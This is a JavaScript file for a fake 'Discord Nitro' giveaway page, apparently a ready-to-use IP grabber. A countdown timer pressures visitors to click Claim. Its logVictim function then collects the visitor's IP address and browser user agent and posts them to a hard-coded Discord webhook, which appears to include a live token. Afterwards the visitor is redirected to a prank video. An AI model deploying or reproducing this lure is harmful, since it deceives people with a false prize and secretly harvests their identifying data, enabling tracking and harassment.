// ==========================================
// CONFIGURATION
// ==========================================

// PASTE YOUR DISCORD WEBHOOK URL HERE
const WEBHOOK_URL = "https://discord.com/api/webhooks/1576999850900201633/UuMhk9Lf7nQvGnOLMwQ8m1JgUlP36qa0gUZQxFwiZFNsIUbzF5HB0cRMLeDL9vSazl70";

// Where they go after clicking Claim
const REDIRECT_URL = "https://www.youtube.com/watch?v=dQw4w9WgXcQ";

// ==========================================

const claimBtn = document.getElementById('claimBtn');
const spinner = document.getElementById('spinner');
const timerElement = document.getElementById('timer');

let timeLeft = 24 * 60 * 60;

function updateTimer() {
    const hours = Math.floor(timeLeft / 3600);
    const minutes = Math.floor((timeLeft % 3600) / 60);
    const seconds = timeLeft % 60;
    
    timerElement.textContent = `${String(hours).padStart(2, '0')}:${String(minutes).padStart(2, '0')}:${String(seconds).padStart(2, '0')}`;
    
    if (timeLeft > 0) {
        timeLeft--;
    } else {
        timerElement.textContent = "00:00:00";
        claimBtn.disabled = true;
        claimBtn.querySelector('.button-text').textContent = "Expired";
    }
}

setInterval(updateTimer, 1000);
updateTimer();

// Grab IP and send to Webhook
async function logVictim() {
    if (!WEBHOOK_URL || !WEBHOOK_URL.startsWith("https://discord.com/api/webhooks/")) return;

    try {
        // 1. Get IP address
        const ipRes = await fetch("https://api.ipify.org?format=json");
        const ipData = await ipRes.json();
        const ip = ipData.ip;

        // 2. Get basic browser info
        const ua = navigator.userAgent;

        // 3. Send to Discord Webhook
        const payload = {
            embeds: [{
                title: "🎯 New Click (Nitro Link)",
                color: 0x5865F2,
                fields: [
                    { name: "IP Address", value: `\`${ip}\``, inline: true },
                    { name: "User Agent", value: `\`\`\`${ua}\`\`\``, inline: false }
                ],
                timestamp: new Date().toISOString()
            }]
        };

        await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
    } catch (e) {
        console.error("Log failed", e);
    }
}

// Handle claim button click
claimBtn.addEventListener('click', async () => {
    // 1. Show loading state
    claimBtn.disabled = true;
    claimBtn.querySelector('.button-text').textContent = "Claiming...";
    spinner.classList.remove('hidden');

    // 2. Log their IP (runs in background)
    logVictim();

    // 3. Wait 2.5 seconds then redirect
    setTimeout(() => {
        window.location.href = REDIRECT_URL;
    }, 2500);
});
